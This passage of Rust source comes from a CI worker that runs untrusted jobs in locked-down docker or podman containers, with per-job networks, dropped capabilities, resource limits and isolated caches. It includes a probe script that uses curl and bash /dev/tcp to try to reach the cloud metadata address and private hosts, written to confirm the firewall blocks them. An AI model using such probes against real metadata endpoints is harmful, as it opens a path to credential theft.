        Some(format!("the job could not start another process: its limit is {} processes and threads", named("AVP_SANDBOX_PIDS", limits.pids.map(|p| p.to_string()))))
    } else if exit == 137 && limits.memory.is_some() {
        Some(format!("the step was killed (SIGKILL), most likely at the job's memory limit, {}", named("AVP_SANDBOX_MEMORY", limits.memory.clone())))
    } else {
        None
    }
}

/// Bytes under `dir`, links not followed.
fn size_of(dir: &Path) -> u64 {
    let mut size = 0;
    let mut todo = vec![dir.to_path_buf()];
    while let Some(d) = todo.pop() {
        for e in fs::read_dir(&d).into_iter().flatten().flatten() {
            let Ok(m) = e.metadata() else { continue };
            if m.is_dir() {
                todo.push(e.path());
            } else {
                size += m.len();
            }
        }
    }
    size
}

/// AVP_SANDBOX=docker (or podman): a worker that runs strangers' code runs each job in a container
/// of its own, removed when the job ends. Only the job's folders are mounted (at the same path, so
/// that the setup's links and `{data}` still resolve), the root is read-only, /tmp a tmpfs of its
/// own, the user not root, no capability, no new privilege, and its network is its own: a bridge
/// named `avpj*` that the machine's firewall keeps from the cloud's metadata, the private ranges
/// and the host (docs/GUIDE.md, "Proofs in a sandbox"). A worker that cannot have all of it does
/// not start.
#[derive(Clone, Debug)]
pub struct Sandbox {
    pub tool: &'static str,
    /// The image when avp.toml names none (AVP_SANDBOX_IMAGE).
    pub image: String,
    /// uid:gid the steps run as: the worker's own, so that the job's folder is theirs.
    pub user: String,
    pub limits: Limits,
    /// What labels this worker's containers and networks (its data folder): a worker that starts
    /// again removes what it left, and only that.
    pub owner: String,
    /// The OCI runtime jobs and services run under (AVP_SANDBOX_RUNTIME): `runsc`, gVisor, gives
    /// each container a kernel of its own in front of the machine's. None: the tool's default, runc.
    pub runtime: Option<String>,
}

/// The networks' bridges are named `avpj` and 11 characters: the firewall's rules match `avpj+`.
pub const BRIDGE_PREFIX: &str = "avpj";

/// Whether the job's network keeps what it must out: run in the job's container, it tries each
/// `host:port` of $AVP_PROBE with curl, or bash and timeout, and says what answered.
const PROBE: &str = r#"for t in $AVP_PROBE; do
  if command -v curl >/dev/null 2>&1; then
    curl -s -o /dev/null -m 4 "http://$t/"; c=$?
    [ $c = 7 ] || [ $c = 28 ] || echo "reached $t"
  elif command -v bash >/dev/null 2>&1 && command -v timeout >/dev/null 2>&1; then
    timeout 4 bash -c "exec 3<>/dev/tcp/${t%:*}/${t##*:}" 2>/dev/null && echo "reached $t"
  else
    echo "no probe"; exit 0
  fi
done
echo probed"#;

impl Sandbox {
    /// AVP_SANDBOX, AVP_SANDBOX_IMAGE, AVP_SANDBOX_USER and the limits. None: no sandbox asked.
    pub fn from_env(data: &Path) -> Result<Option<Sandbox>> {
        let asked = std::env::var("AVP_SANDBOX").unwrap_or_default();
        let tool = match asked.trim() {
            "" => return Ok(None),
            "docker" => "docker",
            "podman" => "podman",
            other => anyhow::bail!("AVP_SANDBOX={other}: docker or podman"),
        };
        let answers = Command::new(tool).arg("version").stdout(Stdio::null()).stderr(Stdio::null()).status().is_ok_and(|s| s.success());
        anyhow::ensure!(answers, "AVP_SANDBOX={tool}: `{tool} version` does not answer on this machine");
        let image = std::env::var("AVP_SANDBOX_IMAGE").ok().filter(|i| !i.trim().is_empty()).context("AVP_SANDBOX_IMAGE: the image a job runs in when its avp.toml names none ([check] image)")?;
        #[cfg(unix)]
        let own = unsafe { format!("{}:{}", libc::getuid(), libc::getgid()) };
        #[cfg(not(unix))]
        let own = String::new();
        let user = std::env::var("AVP_SANDBOX_USER").ok().filter(|u| !u.trim().is_empty()).unwrap_or(own);
        anyhow::ensure!(!["", "0", "root"].contains(&user.split(':').next().unwrap_or("")), "the sandbox runs steps as a user other than root: a worker started as root names one, AVP_SANDBOX_USER=uid:gid, who owns its data folder");
        image_ref(image.trim()).map_err(|e| anyhow::anyhow!("AVP_SANDBOX_IMAGE: {e}"))?;
        let runtime = std::env::var("AVP_SANDBOX_RUNTIME").ok().map(|r| r.trim().to_string()).filter(|r| !r.is_empty());
        if let Some(rt) = &runtime {
            // Asked for and absent, it is not quietly runc: the worker does not start.
            anyhow::ensure!(rt.chars().all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_'), "AVP_SANDBOX_RUNTIME={rt}: a runtime's name, `runsc` for gVisor");
            let known = Command::new(tool).args(["info", "--format", "{{json .Runtimes}}"]).stderr(Stdio::null()).output().map(|o| String::from_utf8_lossy(&o.stdout).to_string()).unwrap_or_default();
            anyhow::ensure!(tool == "podman" || known.contains(&format!("\"{rt}\"")), "AVP_SANDBOX_RUNTIME={rt}: {tool} on this machine has no such runtime (it has {}): install it (gVisor: runsc install), or leave the variable out to run jobs under runc", known.trim());
        }
        Ok(Some(Sandbox { tool, image: image.trim().to_string(), user, limits: Limits::from_env(), owner: data.to_string_lossy().to_string(), runtime }))
    }

    /// This sandbox for one job: the server's limits first.
    pub fn for_job(&self, limits: Limits) -> Sandbox {
        Sandbox { limits: limits.or(self.limits.clone()), ..self.clone() }
    }

    /// Removes the containers and networks an earlier run of this worker left (it was killed).
    pub fn sweep(&self) {
        let label = format!("label=avp.sandbox={}", self.owner);
        for (list, rm) in [(&["ps", "-aq", "--filter"][..], &["rm", "-f", "-v"][..]), (&["network", "ls", "-q", "--filter"][..], &["network", "rm"][..])] {
            let Ok(out) = Command::new(self.tool).args(list).arg(&label).stderr(Stdio::null()).output() else { continue };
            for id in String::from_utf8_lossy(&out.stdout).split_whitespace() {
                let _ = Command::new(self.tool).args(rm).arg(id).stdout(Stdio::null()).stderr(Stdio::null()).status();
            }
        }
    }

    /// Refuses a sandbox whose network reaches the cloud's metadata (169.254.169.254) or what
    /// AVP_SANDBOX_PROBE adds (`host:port`, comma separated: the server's private address): the
    /// firewall's rules are not set on this machine. Run once, as the worker starts.
    pub fn probe(&self, data: &Path) -> Result<()> {
        let dir = data.join("sandbox-probe");
        fs::create_dir_all(&dir)?;
        let jail = Jail::start(self, &self.image, &[], (&dir, &dir), None, &[&dir])?;
        let mut targets = vec!["169.254.169.254:80".to_string()];
        targets.extend(names_in(&std::env::var("AVP_SANDBOX_PROBE").unwrap_or_default()).into_iter().map(String::from));
        let out = jail.exec(&dir, PROBE, &[("AVP_PROBE".into(), targets.join(" ").into())]).env("AVP_PROBE", targets.join(" ")).stdin(Stdio::null()).output()?;
        drop(jail);
        let _ = remove_all(&dir);
        probed(&String::from_utf8_lossy(&out.stdout), &self.image).map_err(|e| anyhow::anyhow!("{e}\n{}", String::from_utf8_lossy(&out.stderr).trim()))
    }

    /// `run -d` of a job's container, as `jail.exec` then runs its steps in it: what makes it a
    /// sandbox is here, in one place.
    fn run_args(&self, image: &str, name: &str, mounts: &[&Path], (home, home_at): (&Path, &Path)) -> Vec<String> {
        let mut a: Vec<String> = ["run", "-d", "--name", name, "--label"].map(String::from).to_vec();
        a.push(format!("avp.sandbox={}", self.owner));
        a.extend(["--network".into(), name.into(), "--init".into(), "--user".into(), self.user.clone()]);
        // Rootless podman maps the worker's own uid into the container, or the job's folder would
        // belong to nobody there.
        if self.tool == "podman" {
            a.push("--userns=keep-id".into());
        }
        a.extend(["--cap-drop", "ALL", "--security-opt", "no-new-privileges", "--read-only"].map(String::from));
        a.extend(runtime_args(&self.runtime));
        let size = self.limits.disk.as_ref().map(|d| format!(",size={d}")).unwrap_or_default();
        a.extend(["--tmpfs".into(), format!("/tmp:rw,nosuid,nodev,mode=1777{size}")]);
        a.extend(limit_args(&self.limits));
        for m in mounts {
            a.extend(["-v".into(), format!("{0}:{0}", m.display())]);
        }
        // The caches a build keeps (cargo's registry, pnpm's store, corepack's pnpm) under the repo's
        // own home, never another repo's: the job's own copy of it (`Workspace::caches`), seen at
        // the line's path, so that what a build kept naming it (cargo's fingerprints) still holds.
        a.extend(["-v".into(), format!("{}:{}", home.display(), home_at.display())]);
        let home = home_at.display();
        for (k, v) in [("HOME", format!("{home}")), ("XDG_CACHE_HOME", format!("{home}/.cache")), ("CARGO_HOME", format!("{home}/.cargo")), ("COREPACK_HOME", format!("{home}/.corepack")), ("npm_config_store_dir", format!("{home}/.pnpm-store")), ("COREPACK_ENABLE_DOWNLOAD_PROMPT", "0".into()), ("TMPDIR", "/tmp".into())] {
            a.extend(["-e".into(), format!("{k}={v}")]);
        }
        // Whatever the image's entrypoint, the container waits for the steps `exec` brings it.
        a.extend(["--entrypoint".into(), "sh".into(), image.into(), "-c".into(), "trap 'exit 0' TERM; while :; do sleep 3600; done".into()]);
        a
    }

    /// `network create` of a job's own network, its bridge named for the firewall's rules.
    fn network_args(&self, name: &str, bridge: &str) -> Vec<String> {
        let mut a: Vec<String> = ["network", "create", "--label"].map(String::from).to_vec();
        a.push(format!("avp.sandbox={}", self.owner));
        match self.tool {
            "podman" => a.extend(["--interface-name".into(), bridge.into()]),
            _ => a.extend(["--driver".into(), "bridge".into(), "-o".into(), format!("com.docker.network.bridge.name={bridge}")]),
        }
        a.push(name.into());
        a
    }
}

/// A job's limits, as `run` reads them: its services' containers get them too.
fn limit_args(limits: &Limits) -> Vec<String> {
    let mut a = vec![];
    if let Some(c) = &limits.cpus {
        a.extend(["--cpus".into(), c.clone()]);
    }
    // The same for swap: a job past its memory is killed, not slowed into the next one's.
    if let Some(m) = &limits.memory {
        a.extend(["--memory".into(), m.clone(), "--memory-swap".into(), m.clone()]);
    }
    if let Some(p) = limits.pids {
        a.extend(["--pids-limit".into(), p.to_string()]);
    }
    a
}

fn runtime_args(runtime: &Option<String>) -> Vec<String> {
    runtime.iter().flat_map(|r| ["--runtime".to_string(), r.clone()]).collect()
}

/// What a database's image needs of root to start: its entrypoint gives its folder to its own user
/// (chown, a mode) and becomes that user (gosu, su-exec), and some listen below 1024. Nothing that
/// reaches past the container: no SYS_ADMIN, no NET_ADMIN, no raw sockets, no module, no ptrace.
const SERVICE_CAPS: [&str; 6] = ["CHOWN", "DAC_OVERRIDE", "FOWNER", "SETGID", "SETUID", "NET_BIND_SERVICE"];

/// An image's name as docker reads one, `registry/name:tag@sha256:...`, and nothing else: one that
/// starts with `-` would be read as an option (`--privileged`), one with a space as two words.
fn image_ref(image: &str) -> std::result::Result<(), String> {
    let ok = !image.is_empty() && image.len() <= 255 && !image.starts_with(['-', '.', '/', ':', '@']) && image.chars().all(|c| c.is_ascii_alphanumeric() || "._-/:@".contains(c));
    if ok { Ok(()) } else { Err(format!("{image:?} is not an image's name (registry/name:tag, letters, digits and . _ - / : @)")) }
}

/// What the probe said: Err when something answered that must not, or when it could not tell.
fn probed(out: &str, image: &str) -> std::result::Result<(), String> {
    let reached: Vec<&str> = out.lines().filter_map(|l| l.strip_prefix("reached ")).collect();
    if !reached.is_empty() {
        Err(format!("a sandboxed job reaches {}: the firewall's rules for the avpj+ bridges are not set on this machine (docs/GUIDE.md, \"Proofs in a sandbox\"), the worker does not start", reached.join(", ")))
    } else if out.lines().any(|l| l == "no probe") {
        Err(format!("the image {image} has neither curl nor bash and timeout: the worker cannot check that a job does not reach the cloud's metadata, and does not start"))
    } else if !out.lines().any(|l| l == "probed") {
        Err(format!("the sandbox's network could not be checked in {image}: the worker does not start"))
    } else {
        Ok(())
    }
}

/// Whether /proc/net/tcp (and tcp6) lists `port` listening: how a sandboxed service is seen ready,
/// from inside the job's network, whatever the image has.
fn listens(table: &str, port: u16) -> bool {
    table.lines().any(|l| {
        let f: Vec<&str> = l.split_whitespace().collect();
        f.len() > 3 && f[3] == "0A" && f[1].rsplit(':').next().and_then(|p| u16::from_str_radix(p, 16).ok()) == Some(port)
    })
}

/// One job's container and its network, up. Dropped, whatever ended the job, both are removed with
/// all they hold: what a step started, what it wrote outside its folder.
pub struct Jail {
    tool: &'static str,
    name: String,
    limits: Limits,
    deadline: Option<Instant>,
    /// What the disk limit measures: the job's folder and its own caches.
    dirs: Vec<PathBuf>,
    /// The worker's label, and the runtime: its services' containers get them too.
    owner: String,
    runtime: Option<String>,
}

impl Jail {
    /// The job's network, then its container from `image`, `mounts` read-write at the same path
    /// and `home` the job's caches (on the machine, and where the container sees it). Err says why:
    /// the job runs nothing outside its sandbox.
    fn start(sb: &Sandbox, image: &str, mounts: &[&Path], home: (&Path, &Path), deadline: Option<Instant>, dirs: &[&Path]) -> Result<Jail> {
        image_ref(image).map_err(|e| anyhow::anyhow!("[check] image: {e}"))?;
        let id = ulid::Ulid::new().to_string().to_lowercase();
        let jail = Jail { tool: sb.tool, name: format!("avp-job-{id}"), limits: sb.limits.clone(), deadline, dirs: dirs.iter().map(|d| d.to_path_buf()).collect(), owner: sb.owner.clone(), runtime: sb.runtime.clone() };
        fs::create_dir_all(home.0)?;
        let bridge = format!("{BRIDGE_PREFIX}{}", &id[id.len() - 11..]);
        for args in [sb.network_args(&jail.name, &bridge), sb.run_args(image, &jail.name, mounts, home)] {
            // Pulls the image the first time: as long as it takes.
            let out = Command::new(sb.tool).args(&args).stdin(Stdio::null()).output().with_context(|| format!("{} {}", sb.tool, args[0]))?;
            anyhow::ensure!(out.status.success(), "the job's sandbox did not start ({} {} {image}): {}", sb.tool, args[0], tail(&String::from_utf8_lossy(&out.stderr)));
        }
        Ok(jail)
    }

    /// `sh -c command` in the container, in `dir`: `vars` passed by name only, the client takes
    /// their values from its own environment (a secret never shows in a process list).
    fn exec(&self, dir: &Path, command: &str, vars: &[(OsString, OsString)]) -> Command {
        let mut cmd = Command::new(self.tool);
        cmd.args(exec_args(&self.name, dir, vars, command));
        cmd
    }

    /// `f` while every process of the job is frozen (`pause`). Not frozen, nothing is run: an error.
    fn frozen(&self, f: impl FnOnce() -> Artifacts) -> Artifacts {
        let paused = Command::new(self.tool).args(["pause", self.name.as_str()]).stdout(Stdio::null()).stderr(Stdio::null()).status().is_ok_and(|s| s.success());
        if !paused {
            return Artifacts { error: Some("the job's container could not be paused to pack its artifacts: none packed".into()), ..Default::default() };
        }
        let a = f();
        let _ = Command::new(self.tool).args(["unpause", self.name.as_str()]).stdout(Stdio::null()).stderr(Stdio::null()).status();
        a
    }

    /// Stops what runs in it, at once: a cancelled step, or one past a limit.
    fn kill(&self) {
        let _ = Command::new(self.tool).args(["kill", self.name.as_str()]).stdout(Stdio::null()).stderr(Stdio::null()).status();
    }

    /// The limit the job went past, if it did: its time, or its folder's size (measured every 15 s
    /// at most, `measured` the last time).
    fn over(&self, measured: &mut Instant) -> Option<String> {
        if let (Some(deadline), Some(t)) = (self.deadline, self.limits.timeout_s) {
            if Instant::now() >= deadline {
                return Some(format!("the job ran past its time limit, {t}s (AVP_WORKER_RUN_S): stopped"));
            }
        }
        let max = self.limits.disk.as_deref().and_then(bytes)?;
        if measured.elapsed() < Duration::from_secs(15) {
            return None;
        }
        *measured = Instant::now();
        (self.dirs.iter().map(|d| size_of(d)).sum::<u64>() > max).then(|| format!("the job's folder went past its disk limit, AVP_SANDBOX_DISK={}: stopped", self.limits.disk.as_deref().unwrap_or_default()))
    }

    /// Whether something listens on `port` in the job's network.
    fn listening(&self, port: u16) -> bool {
        let out = Command::new(self.tool).args(["exec", self.name.as_str(), "cat", "/proc/net/tcp", "/proc/net/tcp6"]).stdin(Stdio::null()).stderr(Stdio::null()).output();
        out.is_ok_and(|o| listens(&String::from_utf8_lossy(&o.stdout), port))
    }

    /// What a service's container adds to `run`: the job's network itself, so that `localhost:{port}`
    /// reaches it from a step as it does on a machine, nothing published on the host, no folder of
    /// the machine, the job's limits and runtime, and the worker's label (a worker killed mid-job
    /// sweeps it as it sweeps the job's). Its image starts as it wants (a database starts as root)
    /// with only the capabilities a database's entrypoint needs, and gains no privilege.
    fn service_args(&self) -> Vec<String> {
        let mut a = vec!["--network".into(), format!("container:{}", self.name), "--label".into(), format!("avp.sandbox={}", self.owner), "--cap-drop".into(), "ALL".into()];
        for cap in SERVICE_CAPS {
            a.extend(["--cap-add".into(), cap.into()]);
        }
        a.extend(["--security-opt".into(), "no-new-privileges".into()]);
        a.extend(runtime_args(&self.runtime));
        a.extend(limit_args(&self.limits));
        a
    }
}

impl Drop for Jail {
    fn drop(&mut self) {
        let quiet = |args: &[&str]| {
            let _ = Command::new(self.tool).args(args).stdout(Stdio::null()).stderr(Stdio::null()).status();
        };
        quiet(&["rm", "-f", "-v", self.name.as_str()]);
        quiet(&["network", "rm", self.name.as_str()]);
    }
}

/// `exec` of one command in a job's container: each variable by its name alone.
fn exec_args(name: &str, dir: &Path, vars: &[(OsString, OsString)], command: &str) -> Vec<String> {
    let mut a: Vec<String> = vec!["exec".into(), "-w".into(), dir.to_string_lossy().to_string()];
    let mut named = BTreeSet::new();
    for (k, _) in vars {
        if named.insert(k.to_string_lossy().to_string()) {
            a.extend(["-e".into(), k.to_string_lossy().to_string()]);
        }
    }
    a.extend([name.into(), "sh".into(), "-c".into(), command.into()]);
    a
}

/// The test files of the tree that name one of the task's non-code files (a stylesheet a test reads
/// as text, a fixture, a migration). Names shorter than five characters are too common to mean it.
pub fn tests_naming(objects: &Objects, tree: &Tree, files: &[String]) -> Vec<String> {
    let names: Vec<&str> = files
        .iter()
        .filter(|f| !is_code(f) && tree.contains_key(f.as_str()))
        .filter_map(|f| Path::new(f).file_name().and_then(|n| n.to_str()))
        .filter(|n| n.len() >= 5)
        .collect();
    if names.is_empty() {
        return vec![];
    }
    let test = Regex::new(r"(^|/)(test_[^/]+\.py|[^/]+[._](test|spec)\.[cm]?[jt]sx?|[^/]+_test\.(go|py)|[^/]+[._]test\.py)$").unwrap();
    tree.iter()
        .filter(|(p, _)| test.is_match(p))
        .filter(|(_, e)| objects.get(&e.blob).map(|b| { let text = String::from_utf8_lossy(&b); names.iter().any(|n| text.contains(n)) }).unwrap_or(false))
        .map(|(p, _)| p.clone())
        .collect()
}

/// A test file by its name or its folder: a source file a stack trace names is not one to run.
pub fn is_test_file(path: &str) -> bool {
    let name = path.rsplit('/').next().unwrap_or(path);
    let dirs = &path[..path.len() - name.len()];
    [".test.", ".spec.", "_test.", "_spec.", ".e2e."].iter().any(|m| name.contains(m))
        || name.starts_with("test_")
        || dirs.split('/').any(|d| matches!(d, "test" | "tests" | "__tests__" | "e2e"))
}

/// Whether `path` sits in the package of one of `files`: the same first two folders
/// (`apps/daemon/...`), or the same first one for a path that has only one.
pub fn same_package(path: &str, files: &[String]) -> bool {
    let root = |p: &str| p.split('/').take(if p.matches('/').count() >= 2 { 2 } else { 1 }).collect::<Vec<_>>().join("/");
    let mine = root(path);
    files.iter().any(|f| root(f) == mine)
}

pub fn is_code(path: &str) -> bool {
    Regex::new(r"\.(tsx?|jsx?|mjs|cjs|mts|cts|vue|svelte|py|rs|go)$").unwrap().is_match(path)
}

/// The retry of a red shard on the test files it names, `{files}` filled in. None when it names no
/// test file: what failed is not a test, and the whole shard runs again.
pub fn retry_command(retry: &str, named: &[String]) -> Option<String> {
    let tests: Vec<&str> = named.iter().map(String::as_str).filter(|p| is_test_file(p)).collect();
    (!tests.is_empty()).then(|| retry.replace("{files}", &tests.join(" ")))
}

/// Files a failing output names, skipping a runner's "passed" lines.
pub fn failed_files(output: &str, known: &Tree) -> Vec<String> {
    // Colors first: a runner that colors its lines ("\x1b[32m✓\x1b[39m test/a.test.ts") hid the mark
    // of a file that passed, and every file it ran was blamed (25/10 bench: the task was told to
    // wait for whoever held the passing ones).
    let colors = Regex::new(r"\x1b\[[0-9;?]*[A-Za-z]").unwrap();
    let output = colors.replace_all(output, "");
    let passed = Regex::new(r"^\s*(?:[✓✔√]|PASS\b|ok \d)").unwrap();
    let file = Regex::new(r"(?:^|[\s(])((?:\./)?[A-Za-z0-9_@.-][A-Za-z0-9_@./-]*\.(?:tsx?|jsx?|mjs|cjs|mts|cts|vue|svelte|py|rs|go))(?:[(:\s]|$)").unwrap();
    let mut out = BTreeSet::new();
    for line in output.lines() {
        if passed.is_match(line) {
            continue;
        }
        for c in file.captures_iter(line) {
            let p = c[1].trim_start_matches("./").to_string();
            if known.contains_key(&p) {
                out.insert(p);
            } else if let Some(full) = by_suffix(&p, known) {
                out.insert(full);
            }
        }
    }
    out.into_iter().collect()
}

/// The one file of the tree whose path ends with `named`: a runner started in a package's folder
/// (`pnpm --filter daemon exec vitest`) names `test/a.test.ts` for `apps/daemon/test/a.test.ts`. A
/// bare file name, or one that two files end with, is no one's.
fn by_suffix(named: &str, known: &Tree) -> Option<String> {
    if !named.contains('/') {
        return None;
    }
    let tail = format!("/{named}");
    let mut found = known.keys().filter(|k| k.ends_with(&tail));
    let first = found.next()?;
    found.next().is_none().then(|| first.clone())
}

/// The lines of a red output that name a failing test (a runner's FAIL, vitest's `×`, `✗`), each
/// once, in their order: what a flaky shard failed on. Colors go, and so does a duration at the end
/// (`12ms`, `(12 ms)`), which changes from one run to the next: the same test reads the same in
/// every flake.
pub fn failing_tests(output: &str) -> Vec<String> {
    let colors = Regex::new(r"\x1b\[[0-9;?]*[A-Za-z]").unwrap();
    let duration = Regex::new(r"\s+\(?\d+(?:\.\d+)?\s?ms\)?$").unwrap();
    // A count of none (`git-bridge: 19 PASS, 0 FAIL`) names no failure: 27 such lines read as
    // flaky tests in AVP Live (28/10).
    let none = Regex::new(r"\b0\s+(?:FAIL\w*|failed|failures?)\b").unwrap();
    let mut out: Vec<String> = Vec::new();
    for line in colors.replace_all(output, "").lines() {
        let said = none.replace_all(line, "");
        if !(said.contains("FAIL") || said.contains('×') || said.contains('✗')) {
            continue;
        }
        let line: String = duration.replace(line.trim(), "").chars().take(300).collect();
        if !out.contains(&line) {
            out.push(line);
        }
        if out.len() == 50 {
            break;
        }
    }
    out
}

/// Where a job's caches are: its setup's folder and its home (cargo's registry, pnpm's store).
struct Caches {
    setup: PathBuf,
    home: PathBuf,
    /// Where the job's container sees `home`: the line's own path, the same for every job of the
    /// repo, so that what a build kept naming it (cargo's fingerprints) holds from one to the next.
    home_at: PathBuf,
    /// In a sandbox, the job's own copy of the line's caches, `setup` and `home` in it.
    own: Option<PathBuf>,
}

/// Who left a slot's folder as the line's: a green shard of the whole suite.
const LINE: &str = "line";

/// How many tasks of one repo keep their own caches on a worker: the most recent ones.
const OWN_CACHES: usize = 4;

/// The jobs on each own copy now, so that a prune never takes one from under a job.
static OWN_IN_USE: Mutex<BTreeMap<PathBuf, usize>> = Mutex::new(BTreeMap::new());

/// Whether a job runs what the line holds, a shard of the whole suite on a landed position: the
/// only proof whose caches the next proofs may trust once it is green.
fn of_the_line(name: &str) -> bool {
    name.starts_with("line-")
}

/// What `settle` needs once a sandboxed job is over, whatever ended it: dropped last in
/// `check_steps`, after the job's container.
struct Settle<'a> {
    ws: &'a Workspace,
    caches: Caches,
    name: String,
    slot: PathBuf,
    left_by: PathBuf,
    keep: Vec<String>,
    green: bool,
}

impl Drop for Settle<'_> {
    fn drop(&mut self) {
        self.ws.settle(self);
    }
}

/// `from` copied to `to`, links as links, by the machine's `cp`: on Linux a reflink where the disk
/// has them (XFS, btrfs), so a cache of gigabytes is copied in seconds. Nothing to copy, nothing done.
fn clone_dir(from: &Path, to: &Path) -> Result<()> {
    if !fs::symlink_metadata(from).is_ok_and(|m| m.is_dir()) {
        return Ok(());
    }
    if let Some(parent) = to.parent() {
        fs::create_dir_all(parent)?;
    }
    let mut cp = Command::new("cp");
    cp.arg("-a");
    #[cfg(target_os = "linux")]
    cp.arg("--reflink=auto");
    let out = cp.arg(from).arg(to).stdin(Stdio::null()).output()?;
    anyhow::ensure!(out.status.success(), "cp {}: {}", from.display(), String::from_utf8_lossy(&out.stderr).trim());
    Ok(())
}

/// `to` becomes what `from` is: moved, or copied when `copy` (the slot keeps its own). The old `to`
/// goes once the new one is in place. A link is refused: the line's caches hold folders.
fn replace_dir(from: &Path, to: &Path, copy: bool) -> Result<()> {
    let Ok(meta) = fs::symlink_metadata(from) else { return Ok(()) };
    anyhow::ensure!(meta.is_dir(), "{} is not a folder", from.display());
    let id = ulid::Ulid::new().to_string().to_lowercase();
    let name = to.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
    let (fresh, old) = (to.with_file_name(format!(".{name}.{id}.new")), to.with_file_name(format!(".{name}.{id}.old")));
    if copy {
        clone_dir(from, &fresh)?;
    } else {
        if let Some(parent) = fresh.parent() {
            fs::create_dir_all(parent)?;
        }
        fs::rename(from, &fresh)?;
    }
    let had = fs::rename(to, &old).is_ok();
    fs::rename(&fresh, to)?;
    if had {
        remove_all(&old)?;
    }
    Ok(())
}

pub struct Workspace {
    pub work: PathBuf,
    pub cache: PathBuf,
    pub kept: Kept,
    secrets: Given,
    /// AVP_SANDBOX on a worker: the setup and the steps run in a container of the job's own.
    sandbox: Option<Sandbox>,
}

/// Where the values of the secrets a proof's steps name come from.
enum Given {
    /// The server's store (AVP Cloud's, see `seam::secret_values`), in this data folder, for this repo.
    Store(PathBuf, String),
    /// What the job a worker claimed carries: a worker keeps none.
    Sent(BTreeMap<String, String>),
}

/// The steps a check runs, each with the secrets it gets, `[check] secrets` and its own (no more
/// than the line's, for a task that changes avp.toml): the command of a shard of the whole suite
/// (its part names its secrets), one part of a task's proof, or every step.
fn steps_of(cfg: &CheckConfig, steps_override: Option<&str>, part: Option<&Part>) -> Vec<ConfiguredStep> {
    let mut steps: Vec<ConfiguredStep> = match (steps_override, part) {
        (Some(cmd), p) => vec![ConfiguredStep { name: "full".into(), run: cmd.to_string(), needs_files: false, split: None, parts: None, own_job: false, secrets: p.map(|p| p.secrets.clone()).unwrap_or_default(), artifacts: p.map(|p| p.artifacts.clone()).unwrap_or_default(), registry: RegistryMode::Off }],
        (None, Some(Part { step: Some(only), .. })) => cfg.steps.iter().filter(|s| &s.name == only).cloned().collect(),
        (None, Some(p)) => cfg.steps.iter().filter(|s| !p.skip.contains(&s.name)).cloned().collect(),
        (None, None) => cfg.steps.clone(),
    };
    let line = part.and_then(|p| p.line_secrets.as_ref());
    for s in &mut steps {
        let own = std::mem::take(&mut s.secrets);
        for name in cfg.secrets.iter().chain(&own) {
            if !s.secrets.contains(name) && line.is_none_or(|l| l.contains(name)) {
                s.secrets.push(name.clone());
            }
        }
    }
    steps
}

/// The secrets the steps of a check name: what the server sends with the job a worker claims.
pub fn secrets_named(cfg: &CheckConfig, steps_override: Option<&str>, part: Option<&Part>) -> BTreeSet<String> {
    steps_of(cfg, steps_override, part).into_iter().flat_map(|s| s.secrets).collect()
}

impl Workspace {
    pub fn new(data: &Path, repo: &str) -> Self {
        Self { work: data.join("work").join(repo), cache: data.join("cache").join(repo), kept: Kept::new(data), secrets: Given::Store(data.to_path_buf(), repo.to_string()), sandbox: None }
    }

    /// The repo names folders of this machine (its work, its caches): one name, the server's id for
    /// it, never a path into another repo's, whatever a job says.
    fn one_repo(&self) -> Result<()> {
        let name = self.cache.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
        anyhow::ensure!(safe_path(&name) && self.cache.parent().and_then(|p| p.file_name()) == Some(std::ffi::OsStr::new("cache")), "{:?} is not a repo's name: a job names one", self.cache.display());
        Ok(())
    }

    /// On a worker started with AVP_SANDBOX: each check in a container of its own.
    pub fn with_sandbox(mut self, sandbox: Option<Sandbox>) -> Self {
        self.sandbox = sandbox;
        self
    }

    /// The job's container when there is a sandbox, with `mounts` and the job's home (its caches):
    /// the sandbox's image unless avp.toml names one. None without a sandbox.
    fn jail(&self, cfg: &CheckConfig, mounts: &[&Path], caches: &Caches, dir: &Path, deadline: Option<Instant>) -> Result<Option<Jail>> {
        let Some(sb) = &self.sandbox else { return Ok(None) };
        let image = cfg.image.as_deref().filter(|i| !i.trim().is_empty()).unwrap_or(&sb.image);
        let measured: Vec<&Path> = std::iter::once(dir).chain(caches.own.as_deref()).collect();
        Ok(Some(Jail::start(sb, image, mounts, (&caches.home, &caches.home_at), deadline, &measured)?))
    }

    /// The caches a job uses. Without a sandbox, the repo's own: a team's machine runs its own code.
    /// In a sandbox, what one job writes no other job trusts until the line does: a task's jobs work
    /// on a copy of the line's caches of their own, kept for its next proofs, and a shard of the
    /// whole suite on a fresh copy, which becomes the line's only once it is green (`settle`).
    fn caches(&self, name: &str) -> Result<Caches> {
        let (setup, home) = (self.cache.join("setup"), self.cache.join("home"));
        if self.sandbox.is_none() {
            return Ok(Caches { setup, home: home.clone(), home_at: home, own: None });
        }
        let key = if of_the_line(name) {
            format!(".line-{}", ulid::Ulid::new().to_string().to_lowercase())
        } else if !name.is_empty() && name.len() <= 100 && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_') {
            name.to_string()
        } else {
            blake3::hash(name.as_bytes()).to_hex()[..32].to_string()
        };
        let all = self.cache.join("own");
        let own = all.join(&key);
        let mut used = OWN_IN_USE.lock().unwrap_or_else(|e| e.into_inner());
        if !own.is_dir() {
            // Copied aside, then put in place: a worker stopped halfway leaves no half a cache.
            let seeding = all.join(format!("{key}.seeding"));
            let _ = remove_all(&seeding);
            fs::create_dir_all(&seeding)?;
            for sub in ["setup", "home"] {
                if let Err(e) = clone_dir(&self.cache.join(sub), &seeding.join(sub)) {
                    eprintln!("{name}: the line's {sub} cache not copied, the job starts without it: {e:#}");
                    let _ = remove_all(&seeding.join(sub));
                }
            }
            fs::rename(&seeding, &own)?;
        }
        let _ = crate::view::date_now(&own);
        *used.entry(own.clone()).or_default() += 1;
        // The tasks' copies a worker keeps: the most recent few, never one a job runs on.
        let mut others: Vec<(std::time::SystemTime, PathBuf)> = fs::read_dir(&all).into_iter().flatten().flatten().map(|e| e.path()).filter(|p| !used.contains_key(p)).map(|p| (fs::metadata(&p).and_then(|m| m.modified()).unwrap_or(std::time::UNIX_EPOCH), p)).collect();
        others.sort_by(|a, b| b.0.cmp(&a.0));
        for (i, (_, p)) in others.iter().enumerate() {
            let left = p.file_name().is_some_and(|n| n.to_string_lossy().starts_with('.') || n.to_string_lossy().ends_with(".seeding"));
            if left || i + 1 >= OWN_CACHES {
                let _ = remove_all(p);
            }
        }
